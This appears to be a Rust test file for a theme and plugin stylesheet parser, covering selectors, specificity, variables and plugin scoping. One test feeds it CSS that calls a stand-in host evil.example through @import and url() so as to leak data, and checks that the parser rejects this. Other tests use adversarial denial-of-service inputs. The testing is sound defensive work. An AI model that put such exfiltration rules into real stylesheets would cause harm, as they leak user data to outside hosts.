use super::*;
use gpui_kit::Rgba;

fn sheet(text: &str) -> Stylesheet {
    Stylesheet::parse(text, &Vocabulary::version(1))
}

fn hex(color: Option<Hsla>) -> String {
    let rgba = Rgba::from(color.expect("a color"));
    let byte = |value: f32| (value * 255.).round() as u8;
    format!(
        "#{:02x}{:02x}{:02x}",
        byte(rgba.r),
        byte(rgba.g),
        byte(rgba.b)
    )
}

const SELECTED: [(&str, &str); 1] = [("kind", "document")];

fn tree_item(states: States) -> [Part<'static>; 4] {
    [
        Part::new("window"),
        Part::new("sidebar"),
        Part::new("tree"),
        Part::new("tree-item").states(states).attributes(&SELECTED),
    ]
}

#[test]
fn selectors_match_by_name_descendant_child_state_and_attribute() {
    let stylesheet = sheet(
        r#"
        tree-item { color: #111111 }
        sidebar tree-item { color: #222222 }
        window > tree-item { color: #999999 }
        tree > tree-item:selected { color: #333333 }
        tree-item[kind="folder"] { color: #888888 }
        "#,
    );
    assert!(stylesheet.report().is_empty(), "{:?}", stylesheet.report());
    let none = Variables::new();
    assert_eq!(
        hex(stylesheet
            .style(&tree_item(States::NONE), false, &none)
            .color),
        "#222222"
    );
    assert_eq!(
        hex(stylesheet
            .style(
                &tree_item(States::SELECTED.with(States::HOVER)),
                false,
                &none
            )
            .color),
        "#333333"
    );
    // A part that no rule names has no style.
    assert!(
        stylesheet
            .style(&[Part::new("window")], false, &none)
            .is_empty()
    );
}

#[test]
fn specificity_then_order_decide() {
    let stylesheet = sheet(
        r#"
        tree-item:hover { color: #000001 }
        sidebar tree-item { color: #000002 }
        tree-item { color: #000003; padding: 4px }
        tree-item { color: #000004 }
        "#,
    );
    let none = Variables::new();
    // `:hover` (0, 1, 1) beats two names (0, 0, 2).
    let style = stylesheet.style(&tree_item(States::HOVER), false, &none);
    assert_eq!(hex(style.color), "#000001");
    assert_eq!(style.padding, [Some(Length::Px(4.)); 4]);
    // Two names beat one; among equals the later wins.
    assert_eq!(
        hex(stylesheet
            .style(&tree_item(States::NONE), false, &none)
            .color),
        "#000002"
    );
    let alone = sheet("tree-item { color: #000003 } tree-item { color: #000004 }");
    assert_eq!(
        hex(alone.style(&tree_item(States::NONE), false, &none).color),
        "#000004"
    );
}

#[test]
fn media_selects_rules_by_appearance() {
    let stylesheet = sheet(
        r#"
        editor { color: #111111 }
        @media (prefers-color-scheme: dark) { editor { color: #eeeeee } }
        @media print { editor { color: #ff0000 } }
        "#,
    );
    let editor = [Part::new("window"), Part::new("editor")];
    let none = Variables::new();
    assert_eq!(
        hex(stylesheet.style(&editor, false, &none).color),
        "#111111"
    );
    assert_eq!(hex(stylesheet.style(&editor, true, &none).color), "#eeeeee");
    assert!(matches!(
        stylesheet.report().issues[..],
        [(_, Issue::AtRule(_))]
    ));
}

#[test]
fn variables_inherit_and_settings_win() {
    let stylesheet = sheet(
        r#"
        window { --accent: #5e81ac; --line: var(--accent) }
        sidebar { --accent: #a3be8c }
        tree-item { color: var(--accent); border: 1px solid var(--line); background: var(--missing, #010203) }
        heading { color: var(--nothing) }
        tab { color: var(--loop) ; --loop: var(--loop) }
        "#,
    );
    assert!(stylesheet.report().is_empty(), "{:?}", stylesheet.report());
    let none = Variables::new();
    let style = stylesheet.style(&tree_item(States::NONE), false, &none);
    // The nearest ancestor's value.
    assert_eq!(hex(style.color), "#a3be8c");
    // `--line` was resolved where it is declared: the window's accent.
    assert_eq!(hex(style.border_color), "#5e81ac");
    assert_eq!(style.background, Some(Background::Color(rgb(1, 2, 3))));
    // A setting's value takes precedence.
    let settings = Variables::new().with_settings([("--accent".to_owned(), "#ff0000".to_owned())]);
    assert_eq!(
        hex(stylesheet
            .style(&tree_item(States::NONE), false, &settings)
            .color),
        "#ff0000"
    );
    // An undefined variable without a fallback, and a cycle, do nothing.
    let heading = [Part::new("content"), Part::new("heading")];
    assert!(stylesheet.style(&heading, false, &none).color.is_none());
    assert!(
        stylesheet
            .style(&[Part::new("tab")], false, &none)
            .color
            .is_none()
    );
}

/// Variables that refer to each other many times over cannot make
/// substitution take unbounded time or memory.
#[test]
fn substitution_has_a_budget() {
    let mut variables = HashMap::new();
    for depth in 0..15 {
        let uses: Vec<String> = (depth + 1..=15)
            .map(|next| format!("var(--v{next})"))
            .collect();
        variables.insert(format!("--v{depth}"), uses.join(" "));
    }
    variables.insert("--v15".to_owned(), "x".repeat(4000));
    let started = std::time::Instant::now();
    assert_eq!(
        substitute("var(--v0)", &variables, &mut Budget::new()),
        None
    );
    assert!(started.elapsed() < std::time::Duration::from_secs(1));
    // An ordinary chain resolves.
    let mut ordinary = HashMap::new();
    ordinary.insert("--a".to_owned(), "var(--b) var(--b)".to_owned());
    ordinary.insert("--b".to_owned(), "1px".to_owned());
    assert_eq!(
        substitute("var(--a)", &ordinary, &mut Budget::new()).as_deref(),
        Some("1px 1px")
    );
    // And in a stylesheet, the variable is invalid, so its fallback is
    // used, as in CSS.
    let mut css = String::from("window {");
    for (name, value) in &variables {
        css.push_str(&format!(" {name}: {value};"));
    }
    css.push_str(" } tab { color: var(--v0, red) }");
    let stylesheet = sheet(&css);
    let started = std::time::Instant::now();
    let style = stylesheet.style(
        &[Part::new("window"), Part::new("tab")],
        false,
        &Variables::new(),
    );
    assert!(started.elapsed() < std::time::Duration::from_secs(2));
    assert_eq!(hex(style.color), "#ff0000");
}

fn rgb(r: u8, g: u8, b: u8) -> Hsla {
    Hsla::from(Rgba {
        r: r as f32 / 255.,
        g: g as f32 / 255.,
        b: b as f32 / 255.,
        a: 1.,
    })
}

#[test]
fn unsupported_and_unknown_parts_are_ignored_and_reported() {
    let stylesheet = sheet(
        r#"
        * { color: red }
        tab + tab { color: red }
        tab ~ tab { color: red }
        tab::before { color: red }
        tab:not(:hover) { color: red }
        .class { color: red }
        #id { color: red }
        tab[kind^="x"] { color: red }
        sidebar, :hover { color: red }
        toolbar { color: red }
        sidebar { float: left; transform: none; z-index: 2; color: #123456; font-size: 99px; display: none; color: bogus }
        sidebar { tab { color: red } }
        @import url("x.css");
        @font-face { font-family: X }
        "#,
    );
    let report = stylesheet.report();
    assert_eq!(report.unknown_names, BTreeSet::from(["toolbar".to_owned()]));
    let count = |predicate: fn(&Issue) -> bool| {
        report
            .issues
            .iter()
            .filter(|(_, issue)| predicate(issue))
            .count()
    };
    assert_eq!(
        count(|issue| matches!(issue, Issue::Selector(_))),
        9,
        "{report:?}"
    );
    assert_eq!(
        count(|issue| matches!(issue, Issue::Property(_))),
        3,
        "{report:?}"
    );
    assert_eq!(
        count(|issue| matches!(issue, Issue::AtRule(_))),
        2,
        "{report:?}"
    );
    assert!(
        count(|issue| matches!(issue, Issue::Value(_))) >= 1,
        "{report:?}"
    );
    // Only the supported declarations of the last rules remain.
    let none = Variables::new();
    let style = stylesheet.style(&[Part::new("window"), Part::new("sidebar")], false, &none);
    assert_eq!(hex(style.color), "#123456");
    // Taken as written, layout included.
    assert_eq!(style.font_size, Some(99.));
    assert_eq!(style.display, Some(Display::None));
    assert!(
        stylesheet
            .style(&[Part::new("tab")], false, &none)
            .is_empty()
    );
}

#[test]
fn plugin_views_have_their_own_names_and_more_names_can_be_added() {
    let text = r#"
        plugin-view[id="org.example.kanban"] lane-title:hover { color: #010101 }
        plugin-view card[variant="badge"] { border-radius: 8px }
        lane-title { color: #020202 }
    "#;
    let stylesheet = sheet(text);
    // Outside a plugin view, a plugin's name is unknown.
    assert_eq!(
        stylesheet.report().unknown_names,
        BTreeSet::from(["lane-title".to_owned()])
    );
    let plugin = [("id", "org.example.kanban")];
    let badge = [("variant", "badge")];
    let none = Variables::new();
    let title = [
        Part::new("window"),
        Part::new("pane"),
        Part::new(PLUGIN_VIEW).attributes(&plugin),
        Part::new("lane-title").states(States::HOVER),
    ];
    assert_eq!(hex(stylesheet.style(&title, false, &none).color), "#010101");
    let other = [("id", "org.example.other")];
    let elsewhere = [
        Part::new(PLUGIN_VIEW).attributes(&other),
        Part::new("lane-title").states(States::HOVER),
    ];
    assert!(stylesheet.style(&elsewhere, false, &none).color.is_none());
    let card = [
        Part::new(PLUGIN_VIEW).attributes(&plugin),
        Part::new("card").attributes(&badge),
    ];
    assert_eq!(
        stylesheet.style(&card, false, &none).border_radius,
        Some([8.; 4])
    );
}

#[test]
fn design_tokens_are_variables_that_rules_can_override() {
    let mut theme = Theme::default();
    theme.colors.primary = rgb(0x12, 0x34, 0x56);
    theme.colors.border = rgb(0x65, 0x43, 0x21);
    let variables = Variables::from_theme(&theme);
    let stylesheet = sheet(
        r#"
        tab { color: var(--primary-background); border: 1px solid var(--border); font-family: var(--font-family); border-radius: var(--radius) }
        sidebar { --border: #0a0b0c }
        "#,
    );
    assert!(stylesheet.report().is_empty(), "{:?}", stylesheet.report());
    let style = stylesheet.style(&[Part::new("window"), Part::new("tab")], false, &variables);
    assert_eq!(hex(style.color), "#123456");
    assert_eq!(hex(style.border_color), "#654321");
    assert_eq!(
        style.font_family,
        Some(vec![FontFamily::Named(theme.font_family.to_string())])
    );
    assert_eq!(style.border_radius, Some([f32::from(theme.radius); 4]));
    // A rule's custom property overrides a token below it.
    let inside = [Part::new("sidebar"), Part::new("tab")];
    assert_eq!(
        hex(stylesheet.style(&inside, false, &variables).border_color),
        "#0a0b0c"
    );
    // Every color token of the theme format has a variable.
    assert!(COLOR_TOKENS.len() > 100);
    assert!(variables.tokens.contains_key("--muted-foreground"));
    assert!(variables.tokens.contains_key("--base-red-light"));
}

#[test]
fn plugin_stylesheets_style_only_their_own_views() {
    let text = r#"
        .card { color: #010101 }
        li > .title { color: #020202 }
        #entries [draggable] { color: #030303 }
        .card:first-child { padding: 1em }
        @media (min-width: 600px) { .side { display: flex } }
        @media (max-width: 599px) and (prefers-color-scheme: dark) { .side { display: none } }
    "#;
    let stylesheet =
        Stylesheet::parse_for_plugin(text, &Vocabulary::version(1), "org.example.kanban");
    assert!(
        stylesheet.report().issues.is_empty(),
        "{:?}",
        stylesheet.report()
    );
    let none = Variables::new();
    let own = [("id", "org.example.kanban")];
    let card_class = [("class", "card done")];
    let view = Part::new("plugin-view").attributes(&own);
    let card = [view, Part::new("div").attributes(&card_class)];
    assert_eq!(hex(stylesheet.style(&card, false, &none).color), "#010101");
    // Outside the plugin's views, and in another plugin's, nothing.
    assert!(stylesheet.style(&card[1..], false, &none).is_empty());
    let other = [("id", "org.example.other")];
    let foreign = [Part::new("plugin-view").attributes(&other), card[1]];
    assert!(stylesheet.style(&foreign, false, &none).is_empty());
    // Children, identifiers, attributes, and structural states.
    let title_class = [("class", "title")];
    let title = [
        view,
        Part::new("li"),
        Part::new("span").attributes(&title_class),
    ];
    assert_eq!(hex(stylesheet.style(&title, false, &none).color), "#020202");
    let entries = [("id", "entries")];
    let dragged = [("draggable", "true")];
    let item = [
        view,
        Part::new("ul").attributes(&entries),
        Part::new("li").attributes(&dragged),
    ];
    assert_eq!(hex(stylesheet.style(&item, false, &none).color), "#030303");
    let first = [
        view,
        Part::new("div")
            .attributes(&card_class)
            .states(States::FIRST_CHILD),
    ];
    assert_eq!(
        stylesheet.style(&first, false, &none).padding[0],
        Some(Length::Em(1.))
    );
    // Media queries on the view's width.
    let side_class = [("class", "side")];
    let side = [view, Part::new("aside").attributes(&side_class)];
    assert_eq!(
        stylesheet.style_at(&side, false, Some(800.), &none).display,
        Some(Display::Flex)
    );
    assert_eq!(
        stylesheet.style_at(&side, false, Some(400.), &none).display,
        None
    );
    assert_eq!(
        stylesheet.style_at(&side, true, Some(400.), &none).display,
        Some(Display::None)
    );
    // Themes take no relative lengths or width queries.
    let theme =
        sheet("sidebar { padding: 1em } @media (min-width: 600px) { sidebar { color: red } }");
    assert!(
        theme
            .style(&[Part::new("sidebar")], false, &none)
            .is_empty()
    );
    assert_eq!(theme.report().issues.len(), 2, "{:?}", theme.report());
}

#[test]
fn later_origins_overlay_earlier_ones() {
    let plugin = sheet("tab { color: #000001; padding: 2px }");
    let theme = sheet("tab { color: #000002 }");
    let none = Variables::new();
    let chain = [Part::new("tab")];
    let mut style = plugin.style(&chain, false, &none);
    style.overlay(&theme.style(&chain, false, &none));
    assert_eq!(hex(style.color), "#000002");
    assert_eq!(style.padding, [Some(Length::Px(2.)); 4]);
}

#[test]
fn document_parts_with_attributes() {
    let stylesheet = sheet(
        r#"
        content heading[level="2"] { font-size: 24px; font-weight: 700 }
        editor[mode=preview] content { line-height: 1.8 }
        task:checked { text-decoration: line-through }
        "#,
    );
    let level = [("level", "2")];
    let preview = [("mode", "preview")];
    let none = Variables::new();
    let heading = [
        Part::new("editor").attributes(&preview),
        Part::new("content"),
        Part::new("heading").attributes(&level),
    ];
    assert_eq!(
        stylesheet.style(&heading, false, &none).font_size,
        Some(24.)
    );
    assert_eq!(
        stylesheet.style(&heading[..2], false, &none).line_height,
        Some(LineHeight::Multiple(1.8))
    );
    let task = [
        Part::new("content"),
        Part::new("task").states(States::CHECKED),
    ];
    assert_eq!(
        stylesheet.style(&task, false, &none).text_decoration,
        Some(TextDecoration::LineThrough)
    );
}

#[test]
fn selector_backtracking_is_polynomial() {
    // Adversarial 15-compound descendant chain that fails at the outermost
    // compound on a 40-deep matching chain: exponential without memoization.
    let stylesheet = Stylesheet::parse_for_plugin(
        "article div div div div div div div div div div div div div span { color: #ff0000 }",
        &Vocabulary::version(1),
        "org.example.dos",
    );
    let own = [("id", "org.example.dos")];
    let mut chain = vec![
        Part::new("window"),
        Part::new("plugin-view").attributes(&own),
    ];
    for _ in 0..40 {
        chain.push(Part::new("div"));
    }
    chain.push(Part::new("span"));
    let start = std::time::Instant::now();
    let style = stylesheet.style(&chain, false, &Variables::new());
    assert!(style.is_empty());
    assert!(
        start.elapsed() < std::time::Duration::from_millis(100),
        "selector matching took {:?}",
        start.elapsed()
    );
}

#[test]
fn part_style_overlay_preserves_font_size_em_and_list_style() {
    let mut base = PartStyle {
        font_size: Some(14.),
        list_style: Some(ListStyle::Disc),
        ..PartStyle::default()
    };
    let over = PartStyle {
        font_size_em: Some(1.5),
        list_style: Some(ListStyle::Decimal),
        ..PartStyle::default()
    };
    base.overlay(&over);
    assert_eq!(base.font_size, None);
    assert_eq!(base.font_size_em, Some(1.5));
    assert_eq!(base.list_style, Some(ListStyle::Decimal));
}

#[test]
fn plugin_selector_attributes_excludes_synthetic_plugin_view_id() {
    let without_id = Stylesheet::parse_for_plugin(
        ".card { padding: 8px } button:hover { opacity: 0.8 }",
        &Vocabulary::version(1),
        "org.example.journal",
    );
    assert!(!without_id.selector_attributes().contains("id"));
    let with_id = Stylesheet::parse_for_plugin(
        "#composer { padding: 8px }",
        &Vocabulary::version(1),
        "org.example.journal",
    );
    assert!(with_id.selector_attributes().contains("id"));
}

#[test]
fn plugin_root_and_inline_style_share_custom_properties() {
    let stylesheet = Stylesheet::parse_for_plugin(
        ":root { --accent: #ff0000 } .card { padding: 4px }",
        &Vocabulary::version(1),
        "org.example.theme",
    );
    let inline = InlineStyle::parse("color: var(--accent)");
    let own = [("id", "org.example.theme")];
    let cls = [("class", "card")];
    let chain = [
        Part::new("window"),
        Part::new("plugin-view").attributes(&own),
        Part::new("div").attributes(&cls),
    ];
    let style = stylesheet.style_at_with_inline(
        &chain,
        false,
        Some(800.),
        &Variables::new(),
        Some(&inline),
    );
    assert_eq!(hex(style.color), "#ff0000");
    assert_eq!(style.padding, [Some(Length::Px(4.)); 4]);
}

#[test]
fn theme_stylesheet_plugin_view_id_does_not_pollute_selector_attributes() {
    let theme = Stylesheet::parse(
        r#"plugin-view[id="org.example.kanban"] .card { padding: 4px }"#,
        &Vocabulary::version(1),
    );
    assert!(!theme.selector_attributes().contains("id"));
}

#[rstest::rstest]
#[case::direct_self_cycle(vec![("--a", "var(--a)")], "var(--a)", None)]
#[case::mutual_cycle(vec![("--a", "var(--b)"), ("--b", "var(--a)")], "var(--a)", None)]
#[case::three_way_cycle(vec![("--a", "var(--b)"), ("--b", "var(--c)"), ("--c", "var(--a)")], "var(--a)", None)]
fn var_substitution_rejects_cycles(
    #[case] defs: Vec<(&str, &str)>,
    #[case] expr: &str,
    #[case] expected: Option<&str>,
) {
    let vars: HashMap<String, String> = defs
        .into_iter()
        .map(|(k, v)| (k.to_owned(), v.to_owned()))
        .collect();
    let mut budget = Budget::new();
    assert_eq!(substitute(expr, &vars, &mut budget).as_deref(), expected);
}

#[rstest::rstest]
#[case::depth_15_below_limit(15, true)]
#[case::depth_16_at_limit(16, true)]
#[case::depth_17_above_limit(17, false)]
fn var_substitution_stops_above_max_nesting_depth(
    #[case] chain_len: usize,
    #[case] should_resolve: bool,
) {
    let mut vars = HashMap::new();
    for i in 0..chain_len {
        let next = if i + 1 == chain_len {
            "#112233".to_owned()
        } else {
            format!("var(--v{})", i + 1)
        };
        vars.insert(format!("--v{i}"), next);
    }
    let mut budget = Budget::new();
    let resolved = substitute("var(--v0)", &vars, &mut budget);
    if should_resolve {
        assert_eq!(resolved.as_deref(), Some("#112233"));
    } else {
        assert_eq!(resolved, None);
    }
}

#[rstest::rstest]
#[case::at_import("@import url('https://evil.example/leak.css');\nwindow { color: #112233; }")]
#[case::background_url("window { background: url(https://evil.example/pixel.png); }")]
#[case::multiline_comment_and_url(
    "/* multi\nline\ncomment */\nwindow {\n  background: url('https://evil.example/x');\n  color: #334455;\n}"
)]
fn css_exfiltration_rules_are_rejected_and_multiline_blocks_parse(#[case] css: &str) {
    let sheet = Stylesheet::parse(css, &Vocabulary::version(1));
    assert!(
        !sheet.report().issues.is_empty(),
        "expected @import or url() to be reported as an issue for: {css}"
    );
}

proptest::proptest! {
    #![proptest_config(proptest::prelude::ProptestConfig::with_cases(64))]

    #[test]
    fn theme_stylesheet_and_values_never_panic_multiline(
        css in "(?s).{0,512}",
        plugin in "[a-z0-9_-]{1,24}",
        val in "(?s).{0,64}",
        prop_idx in 0usize..50,
    ) {
        use crate::shared::theme_values::{Property, parse_color, parse_value};
        const ALL_PROPERTIES: &[Property] = &[
            Property::Background, Property::Color, Property::FontFamily, Property::FontSize,
            Property::FontWeight, Property::FontStyle, Property::LineHeight, Property::TextDecoration,
            Property::TextAlign, Property::WhiteSpace, Property::TextOverflow, Property::LineClamp,
            Property::Border, Property::BorderWidth, Property::BorderColor, Property::BorderStyle,
            Property::BorderRadius, Property::BoxShadow, Property::Padding, Property::Margin,
            Property::Gap, Property::RowGap, Property::ColumnGap, Property::Opacity,
            Property::Display, Property::Visibility, Property::Overflow, Property::OverflowX,
            Property::OverflowY, Property::Position, Property::Inset, Property::Width,
            Property::Height, Property::MinWidth, Property::MinHeight, Property::MaxWidth,
            Property::MaxHeight, Property::AspectRatio, Property::FlexDirection, Property::FlexWrap,
            Property::FlexGrow, Property::FlexShrink, Property::FlexBasis, Property::Flex,
            Property::AlignItems, Property::AlignSelf, Property::AlignContent, Property::JustifyContent,
            Property::Cursor, Property::ListStyleType,
        ];
        let vocab = Vocabulary::version(1);
        let _ = Stylesheet::parse(&css, &vocab);
        let _ = Stylesheet::parse_for_plugin(&css, &vocab, &plugin);
        let _ = parse_color(&val);
        let _ = parse_value(ALL_PROPERTIES[prop_idx % ALL_PROPERTIES.len()], &val);
    }
}
